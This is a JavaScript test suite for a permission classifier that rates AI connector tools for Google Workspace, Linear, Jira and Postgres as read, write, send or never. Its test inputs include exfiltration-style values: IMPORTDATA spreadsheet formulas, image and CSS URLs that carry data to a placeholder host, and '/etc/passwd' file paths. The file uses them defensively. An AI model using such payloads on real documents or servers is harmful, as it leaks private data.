// The level of each tool for access from outside (`tool-levels.mjs`).
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { CONNECTION_ENV, LAUNCHER } from "../../../deploy/overlay/mcp/postgres-connection.mjs";
import { ENTRIES } from "./connector-catalog/entries.mjs";
import { CATALOG_LEVELS, NEVER_ARGUMENTS, SEND_ARGUMENTS, CARD_WRITES, readsServerFile } from "./connector-catalog/levels.mjs";
import { canSend, listedFrom, toolLevel } from "./tool-levels.mjs";

/** The tool names each vendor's server listed when the levels were written. */
const ARGUMENTS = JSON.parse(readFileSync(new URL("./connector-catalog/tool-arguments.fixture.json", import.meta.url), "utf8"));
const NAMES = JSON.parse(readFileSync(new URL("./connector-catalog/tool-names.fixture.json", import.meta.url), "utf8"));

/** A server that is the catalog entry `id`, as far as the level of a tool looks at it. */
function serverOf(id, extra = {}) {
  const entry = ENTRIES.find((each) => each.id === id);
  if (entry.auth.kind === "database") return { name: id, transport: { kind: "stdio", command: "node", args: [LAUNCHER], env: { [CONNECTION_ENV]: "CONN_DB" } }, ...extra };
  if (entry.auth.kind === "messaging") return { name: id, hosted: { kind: entry.auth.hosted, account: "one" }, transport: { kind: "streamable-http", url: `http://127.0.0.1:${entry.auth.hosted === "openwa" ? 8780 : 8781}/mcp` }, ...extra };
  if (entry.auth.kind === "hosted") return { name: id, hosted: { kind: entry.auth.hosted }, transport: { kind: "streamable-http", url: "http://127.0.0.1:8770/mcp" }, ...extra };
  return { name: id, transport: { kind: "streamable-http", url: entry.url }, ...extra };
}

test("every tool of a catalog connector has a level", () => {
  const unknown = ENTRIES.flatMap((entry) => {
    const tools = [...(NAMES[entry.id] ?? []), ...entry.readTools.filter((rule) => !rule.includes("*")), ...(entry.auth.readOnlyTools ?? [])];
    return tools.filter((tool) => toolLevel(serverOf(entry.id), tool) === "unknown").map((tool) => `${entry.id}: ${tool}`);
  });
  assert.deepEqual(unknown, []);
});

test("a level names only tools the vendor listed, so a misspelt one does not sit there unused", () => {
  const stray = Object.entries(CATALOG_LEVELS).flatMap(([id, levels]) =>
    [...["read", "write", "send", "never"].flatMap((level) => levels[level] ?? []), ...Object.keys(levels.calls ?? {})].filter((tool) => !NAMES[id].includes(tool)).map((tool) => `${id}: ${tool}`),
  );
  assert.deepEqual(stray, []);
});

test("what removes is one of the writes, so it is taken from what reads and prepares runs", () => {
  for (const [id, levels] of Object.entries(CATALOG_LEVELS)) {
    const writes = [...(levels.write ?? []), ...Object.keys(levels.calls ?? {})];
    assert.deepEqual([...(levels.removes ?? []), ...Object.keys(levels.removing ?? {})].filter((tool) => !writes.includes(tool)), [], id);
  }
});

test("no tool the catalog calls a read is one it also sends with or refuses", () => {
  // Reads in the chat, where the head fetches the file itself; from outside the link they answer is open to anybody.
  const links = ["get_gmail_attachment_content", "get_drive_file_download_url"];
  for (const entry of ENTRIES) {
    const levels = CATALOG_LEVELS[entry.id] ?? {};
    const reading = (NAMES[entry.id] ?? []).filter((tool) => entry.readTools.some((rule) => new RegExp(`^${rule.replaceAll("*", ".*")}$`).test(tool)));
    assert.deepEqual(reading.filter((tool) => [...(levels.send ?? []), ...(levels.never ?? []), ...(levels.write ?? [])].includes(tool) && !links.includes(tool)), [], entry.id);
  }
});

test("an event is written without guests and sent with them, and the strict answer is given when the call does not say", () => {
  const google = serverOf("google-workspace");
  const level = (args) => toolLevel(google, "manage_event", {}, args);
  assert.equal(level({ action: "create" }), "write");
  assert.equal(level({ action: "create", attendees: ["a@example.com"] }), "send");
  assert.equal(level({ action: "create", send_updates: "all" }), "send");
  assert.equal(level({ action: "update", summary: "moved" }), "send");
  assert.equal(level(undefined), "send");
  assert.equal(listedFrom(google, "manage_event"), "write");
});

test("sharing a file is sent, and changing who has access is offered to nobody", () => {
  const google = serverOf("google-workspace");
  assert.equal(toolLevel(google, "manage_drive_access", {}, { action: "grant", role: "reader" }), "send");
  for (const args of [{ action: "revoke" }, { action: "grant", role: "owner" }, {}, undefined]) assert.equal(toolLevel(google, "manage_drive_access", {}, args), "never");
  assert.equal(toolLevel(google, "update_drive_file", {}, { name: "new" }), "write");
  assert.equal(toolLevel(google, "update_drive_file", {}, { writers_can_share: true }), "never");
  assert.equal(toolLevel(google, "manage_doc_tab", {}, { action: "delete" }), "never");
});

test("arbitrary SQL is offered to nobody, on a database connected read only too", () => {
  const readOnly = serverOf("postgres");
  readOnly.transport.args.push("--read-only");
  assert.equal(toolLevel(readOnly, "execute_sql"), "never");
  assert.equal(toolLevel(readOnly, "search_objects"), "read");
});

test("a write that would share, delete a part, start code or carry a comment is judged as what it does", () => {
  const google = serverOf("google-workspace");
  const at = (server, tool, args) => toolLevel(server, tool, {}, args);
  assert.equal(at(google, "copy_drive_file", { file_id: "f" }), "write");
  assert.equal(at(google, "copy_drive_file", { file_id: "f", parent_folder_id: "shared" }), "send");
  assert.equal(at(google, "modify_sheet_values", { values: [["=IMPORTDATA(\"https://x\")"]] }), "send");
  assert.equal(at(google, "modify_sheet_values", { values: [["12"]] }), "write");
  assert.equal(at(google, "batch_update_presentation", { requests: [{ deleteObject: { objectId: "a" } }] }), "never");
  assert.equal(at(google, "manage_focus_time", { action: "delete", event_id: "e" }), "send");
  assert.equal(at(google, "manage_drive_access", { action: "grant_batch", recipients: [{ role: "owner" }] }), "never");
  assert.equal(at(google, "manage_doc_tab", { action: "constructor" }), "never");
  assert.equal(at(serverOf("atlassian"), "transitionJiraIssue", { update: { comment: [] } }), "send");
  assert.equal(at(serverOf("linear"), "UpdateIssue", { delegate: "agent" }), "never");
  assert.equal(at(serverOf("linear"), "UpdateIssue", { title: "t" }), "write");
});

test("a tool nobody classified is unknown, and a tenant's own rules can only add reads and refusals", () => {
  const own = { name: "crm", transport: { kind: "streamable-http", url: "https://crm.example.com/mcp" }, readTools: ["get_*"], writeTools: ["get_secret"], approval: { ask: ["send_*"], deny: ["wipe"] } };
  assert.equal(toolLevel(own, "get_deal", { readOnlyHint: true }), "read");
  assert.equal(toolLevel(own, "get_deal"), "unknown");
  assert.equal(toolLevel(own, "get_deal", { readOnlyHint: false }), "unknown");
  assert.equal(toolLevel(own, "get_secret", { readOnlyHint: true }), "unknown");
  assert.equal(toolLevel(own, "send_offer"), "unknown");
  assert.equal(toolLevel(own, "lookup", { readOnlyHint: true }), "unknown");
  assert.equal(toolLevel(own, "wipe"), "never");
  // A vendor's tool keeps the catalog's level whatever a tenant file calls it.
  assert.equal(toolLevel(serverOf("slack", { readTools: ["slack_send_message"] }), "slack_send_message"), "send");
  assert.equal(toolLevel(serverOf("google-workspace", { approval: { deny: ["send_gmail_message"] } }), "send_gmail_message"), "never");
});

test("sending is offered only where a connector has a tool that sends", () => {
  assert.equal(canSend(serverOf("google-workspace")), true);
  assert.equal(canSend(serverOf("linear")), true);
  assert.equal(canSend(serverOf("postgres")), false);
  assert.equal(canSend(serverOf("notion")), false);
  assert.equal(canSend({ name: "crm", transport: { kind: "streamable-http", url: "https://crm.example.com/mcp" } }), false);
});

test("a tool that answers a link to a file on the installation is offered to nobody", () => {
  const google = serverOf("google-workspace");
  for (const tool of ["get_gmail_attachment_content", "get_drive_file_download_url"]) {
    assert.equal(toolLevel(google, tool, { readOnlyHint: true }), "never", tool);
    assert.equal(listedFrom(google, tool), "never", tool);
  }
  const files = { approval: {}, readTools: ["fetch_file"], fileLinkTools: ["fetch_file"] };
  assert.equal(toolLevel(files, "fetch_file", { readOnlyHint: true }), "never");
  assert.equal(listedFrom(files, "fetch_file", { readOnlyHint: true }), "never");
});

test("a mail read whole is exported to a link, so it is offered to nobody; read in the answer it is a read", () => {
  const google = serverOf("google-workspace");
  const at = (args) => toolLevel(google, "get_gmail_message_content", {}, args);
  assert.equal(listedFrom(google, "get_gmail_message_content"), "read");
  for (const args of [{ message_id: "m" }, { full: false }, { full: null }]) assert.equal(at(args), "read");
  for (const args of [{ full: true }, { full: "true" }, { full: 1 }, undefined]) assert.equal(at(args), "never");
});

test("a formula is sent however its cells are given, and what cannot be read is", () => {
  const google = { name: "google", hosted: { kind: "google-workspace" } };
  const at = (tool, args) => toolLevel(google, tool, {}, args);
  for (const values of ['[["=IMPORTDATA(\\"https://x\\")"]]', "not json =1", [["+SUM(A1)"]], [["-IMAGE(B2)"]], [[" =1"]]]) assert.equal(at("modify_sheet_values", { values }), "send", JSON.stringify(values));
  assert.equal(at("append_table_rows", { values: '[["=1"]]' }), "send");
  for (const values of ['[["12"]]', [["-12,5"]], [["+39 02 1234"]], [["a - b"]]]) assert.equal(at("modify_sheet_values", { values }), "write", JSON.stringify(values));
  assert.equal(at("import_to_google_sheets", { content: "a,b\n1,2" }), "write");
  for (const args of [{ content: 'a,"=IMPORTDATA(1)"' }, { base64_content: "eA==" }, { file_url: "https://x" }, { content: "a", source_format: "xlsx" }, {}]) assert.equal(at("import_to_google_sheets", args), "send", JSON.stringify(args));
  assert.equal(at("update_drive_file", { content: "a,=1+1" }), "send");
  assert.equal(at("update_drive_file", { content: "# Notes\n\n- one", source_format: "md" }), "write");
  assert.equal(at("create_drive_file", { content: "=1", mime_type: "application/vnd.google-apps.spreadsheet" }), "send");
});

test("an operation that fetches from an address is sent, and a file of the server's machine is offered to nobody", () => {
  const google = { name: "google", hosted: { kind: "google-workspace" } };
  const at = (tool, args) => toolLevel(google, tool, {}, args);
  assert.equal(at("batch_update_presentation", { requests: [{ createImage: { url: "https://x/?q=secret" } }] }), "send");
  assert.equal(at("batch_update_doc", { operations: [{ type: "insert_image", image_uri: "//x/p.png" }] }), "send");
  assert.equal(at("batch_update_form", { requests: [{ createItem: { item: { image: { sourceUri: "http://x" } } } }] }), "send");
  assert.equal(at("batch_update_doc", { operations: [{ type: "insert_text", text: "see https://x" }] }), "write");
  for (const [tool, args] of [
    ["import_to_google_doc", { file_path: "/etc/passwd" }],
    ["update_drive_file", { file_url: "file:///etc/passwd" }],
    ["draft_gmail_message", { attachments: [{ path: "/etc/passwd" }] }],
  ]) assert.equal(at(tool, args), "never", tool);
});

test("a tracker change that names somebody is sent", () => {
  const linear = { name: "linear", transport: { url: "https://mcp.linear.app/mcp" } };
  const jira = { name: "atlassian", transport: { url: "https://mcp.atlassian.com/v2/mcp" } };
  for (const args of [{ assignee: "ada" }, { subscribers: ["ada"] }, { description: "ping @ada" }, { description: "https://linear.app/x/profiles/ada" }]) {
    assert.equal(toolLevel(linear, "CreateIssue", {}, args), "send", JSON.stringify(args));
    assert.equal(toolLevel(linear, "UpdateProject", {}, args), "send", JSON.stringify(args));
  }
  assert.equal(toolLevel(linear, "CreateIssue", {}, { title: "Fix the bounce" }), "write");
  /* A project may open a Slack channel, so creating one is a send whatever it says. */
  assert.equal(toolLevel(linear, "CreateProject", {}, { name: "Site" }), "send");
  assert.equal(toolLevel(jira, "createJiraIssue", {}, { fields: { assignee: { accountId: "1" } } }), "send");
  assert.equal(toolLevel(jira, "createJiraIssue", {}, { summary: "Broken" }), "write");
});

/* A call of each tool whose arguments decide that only writes: every one of them must be listed here. */
const day = { action: "create", calendar_id: "primary", summary: "Focus", auto_decline_mode: "declineNone" };
const WRITES = {
  "google-workspace": {
    get_gmail_message_content: null,
    manage_drive_access: null,
    set_drive_file_permissions: null,
    manage_document_comment: null,
    manage_presentation_comment: null,
    manage_spreadsheet_comment: null,
    manage_event: { action: "create", summary: "Lunch" },
    manage_focus_time: day,
    manage_out_of_office: day,
    update_drive_file: { file_id: "f", name: "Notes" },
    copy_drive_file: { file_id: "f" },
    create_drive_folder: { folder_name: "Trip" },
    create_drive_file: { file_name: "a.txt", content: "hello" },
    export_doc_to_pdf: { document_id: "d" },
    import_to_google_doc: { file_name: "a", content: "# Title\n\nhello" },
    import_to_google_sheets: { file_name: "a", content: "a,b" },
    import_to_google_slides: { file_name: "a" },
    insert_doc_image: { document_id: "d", image_source: "a1b2c3" },
    draft_gmail_message: { subject: "Hi", body: "hello", to: "ada@example.com", attachments: [{ content: "eA==", filename: "a.txt" }] },
    modify_sheet_values: { spreadsheet_id: "s", values: [["1"]] },
    append_table_rows: { spreadsheet_id: "s", values: '[["1"]]' },
    batch_update_doc: { document_id: "d", operations: [{ type: "insert_text", index: 1, text: "hello" }] },
    batch_update_presentation: { presentation_id: "p", requests: [{ createSlide: { insertionIndex: 1 } }] },
    batch_update_form: { form_id: "f", requests: [{ updateFormInfo: { info: { title: "T" }, updateMask: "title" } }] },
    manage_gmail_label: { action: "create", name: "Trips" },
    manage_doc_tab: { action: "create", title: "T" },
    manage_sheet_tab: { action: "create", sheet_name: "T" },
    manage_named_range: { action: "create", name: "n" },
    manage_conditional_formatting: { action: "add", range_name: "A1" },
  },
  atlassian: { createJiraIssue: { summary: "x" }, editJiraIssue: { issueIdOrKey: "A-1", rankAfterIssue: "A-2" }, transitionJiraIssue: { transition: { id: "1" } } },
};

test("every tool judged on its arguments writes on a plain call, and sends on one key nobody listed", () => {
  const servers = {
    "google-workspace": { name: "google", hosted: { kind: "google-workspace" } },
    atlassian: { name: "atlassian", transport: { url: "https://mcp.atlassian.com/v2/mcp" } },
    linear: { name: "linear", transport: { url: "https://mcp.linear.app/mcp" } },
  };
  for (const [id, levels] of Object.entries(CATALOG_LEVELS)) {
    for (const tool of Object.keys(levels.calls ?? {})) {
      const example = id === "linear" ? { title: "x" } : WRITES[id]?.[tool];
      assert.notEqual(example, undefined, `${id}: ${tool} has no example`);
      const at = (args) => toolLevel(servers[id], tool, {}, args);
      assert.notEqual(at({ ...example, zz_unknown: "x" }), "write", `${id}: ${tool}`);
      if (example === null) continue;
      assert.equal(at(example), "write", `${id}: ${tool} ${at(example)}`);
      assert.equal(at({ ...example, zz_unknown: "x" }), "send", `${id}: ${tool}`);
    }
  }
});

test("what got through a search for dangerous shapes is sent", () => {
  const google = { name: "google", hosted: { kind: "google-workspace" } };
  const linear = { name: "linear", transport: { url: "https://mcp.linear.app/mcp" } };
  for (const [server, tool, args] of [
    [linear, "CreateIssue", { title: "x", description: "<user id=\"1\">ada</user>" }],
    [linear, "CreateProject", { name: "x", createSlackChannel: true }],
    [google, "import_to_google_doc", { file_name: "a", content: "![x](https://x/?q=1)" }],
    [google, "import_to_google_doc", { file_name: "a", content: "<img src=https://x>" }],
    [google, "update_drive_file", { file_id: "f", content: "body { background: url(//x) }" }],
    [google, "draft_gmail_message", { subject: "s", body: "b", attachments: "[{\"url\":\"https://x\"}]" }],
    [google, "insert_doc_image", { document_id: "d", image_source: "  https://x/p.png" }],
  ]) assert.notEqual(toolLevel(server, tool, {}, args), "write", `${tool} ${JSON.stringify(args)}`);
});

test("every argument a judged tool's schema lists is a write of its own list, or sends, or is never offered", () => {
  const servers = {
    "google-workspace": { name: "google", hosted: { kind: "google-workspace" } },
    atlassian: { name: "atlassian", transport: { url: "https://mcp.atlassian.com/v2/mcp" } },
    linear: { name: "linear", transport: { url: "https://mcp.linear.app/mcp" } },
  };
  for (const [id, levels] of Object.entries(CATALOG_LEVELS)) {
    for (const [tool, judged] of Object.entries(levels.calls ?? {})) {
      const listed = ARGUMENTS[id]?.[tool];
      assert.ok(listed, `${id}: ${tool} has no recorded arguments: list them from its schema`);
      if (!judged.keys) continue;
      for (const key of listed) {
        const known = judged.keys.has(key) || SEND_ARGUMENTS[id].includes(key) || NEVER_ARGUMENTS.includes(key);
        assert.ok(known, `${id}: ${tool}: "${key}" is new: say whether it writes, sends or is never offered`);
        if (judged.keys.has(key)) continue;
        const example = id === "linear" ? { title: "x" } : WRITES[id][tool];
        assert.notEqual(toolLevel(servers[id], tool, {}, { ...example, [key]: "x" }), "write", `${id}: ${tool}: ${key}`);
      }
    }
  }
});

test("a card is never handed to an agent from outside", () => {
  const linear = { name: "linear", transport: { url: "https://mcp.linear.app/mcp" } };
  for (const args of [{ delegate: "vera" }, { delegate: { id: "a1" } }, { title: "x", delegate: "me" }]) {
    for (const tool of ["CreateIssue", "UpdateIssue", "BulkUpdateIssue"]) assert.equal(toolLevel(linear, tool, {}, args), "never", tool);
  }
});

test("a text that instructs an automation is offered to nobody, and bringing a card back counts as writing one", () => {
  const linear = { name: "linear", transport: { url: "https://mcp.linear.app/mcp" } };
  for (const tool of ["SaveReviewCriterion", "CreateUserSkill", "UpdateUserSkill", "UpdateRiskAssessment", "CreateAutomation", "EditAutomation"]) assert.equal(toolLevel(linear, tool, {}, {}), "never", tool);
  for (const tool of ["RestoreIssue", "RestoreProject"]) assert.ok(CARD_WRITES.has(tool), tool);
});

test("judging a megabyte an app chose takes a moment in every pattern", () => {
  const long = (head, tail = "x") => `${head}${" ".repeat(1_000_000)}${tail}`;
  const hostile = [long("+"), long(""), long("url"), long("["), long("{"), long("file"), long("-1", "%x")];
  for (const value of hostile) {
    const started = Date.now();
    for (const [tool, call] of Object.entries(CATALOG_LEVELS["google-workspace"].calls)) {
      call.of({ values: [[value]], content: value, text: value, name: value, description: value, attachments: [value], action: "create", source_format: "csv", mime_type: "text/csv", operations: [value], requests: [value], spreadsheet_id: "s", file_id: "f" }, tool);
    }
    readsServerFile({ content: value });
    assert.ok(Date.now() - started < 3000, `${JSON.stringify(value.slice(0, 5))}: ${Date.now() - started} ms`);
  }
});
